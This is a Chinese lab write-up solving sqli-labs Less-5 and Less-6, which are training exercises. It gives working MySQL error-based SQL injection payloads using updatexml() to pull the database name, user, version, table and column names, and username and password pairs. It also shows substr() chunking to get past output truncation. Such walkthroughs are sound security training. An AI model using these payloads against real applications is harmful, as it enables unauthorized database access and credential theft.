# [sqli-labs Less-5~6] updatexml 报错注入

## 原理

- `updatexml()` 的第二个参数需要合法 XPath。
- `concat(0x7e,...)` 把查询结果拼进去并使其非法，数据库报错时就会带出结果；`0x7e` 即 `~`。

## 闭合差异

| 关卡 | 闭合符 | 判断 payload |
| :--: | :--: | --- |
| Less-5 | `'` | `' and 1=1--+` 正常 / `' and 1=2--+` 为空 |
| Less-6 | `"` | `" and 1=1--+` 正常 / `" and 1=2--+` 为空 |

- **Less-5**：访问 `?id=1'` 报 `You have an error in your SQL syntax...`；加 `--+` 后恢复 `You are in...`，说明单引号闭合成功。
- **Less-6**：同理，闭合符换成双引号。

## 通用步骤（以单引号为例）

> Less-6 把每条 payload 开头的 `'` 换成 `"` 即可。

### 获取当前数据库名

```sql
' and updatexml(1,concat(0x7e,(select database()),0x7e),1)--+
```

- 两关均回显 `security`。

### 获取当前用户

```sql
' and updatexml(1,concat(0x7e,(select user()),0x7e),1)--+
```

- Less-6 回显 `root@localhost`。

### 获取数据库版本

```sql
' and updatexml(1,concat(0x7e,(select version()),0x7e),1)--+
```

- Less-6 回显 `5.7.26`；MySQL 5.0 以上自带 `information_schema` 库。

### 爆表名

```sql
' and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database()),0x7e),1)--+
```

- `table_schema=database()` 也可换成具体库名，如 `'security'`。
- Less-6 回显 `emails,referers,uagents,users`。
- `group_concat` 一次输出所有表名，但容易触发长度限制。

### 爆列名

```sql
' and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'),0x7e),1)--+
```

- Less-6 回显 `id,username,password`。

### 爆数据

Less-5 的写法（单行读取）：

```sql
' and updatexml(1,concat(0x7e,(select concat(username,':',password) from users limit 0,1),0x7e),1)--+
```

Less-6 的写法（一次拼接，容易截断）：

```sql
" and updatexml(1,concat(0x7e,(select group_concat(username,'~',password) from security.users),0x7e),1)--+
```

## 回显长度受限

- `updatexml()` 报错信息通常最多显示约 32 个字符，超长会被截断。
- 配合 `limit` 逐行读取，并用 `substr()` 分段截取：

```sql
' and updatexml(1,concat(0x7e,(select substr(password,1,30) from users limit 0,1),0x7e),1)--+
' and updatexml(1,concat(0x7e,(select substr(password,31,30) from users limit 0,1),0x7e),1)--+
```

- `substr(字符串, 起始位置, 截取长度)`：第一行从第 1 个字符取 30 个，第二行从第 31 个字符继续。
- Less-6 按 `limit 0,1 / 1,1 / 2,1` 逐行取，payload 结构相同，只是把 `'` 换成 `"`：

```sql
" and updatexml(1,concat(0x7e,(select substr(password,1,30) from security.users limit 1,1),0x7e),1)--+
```
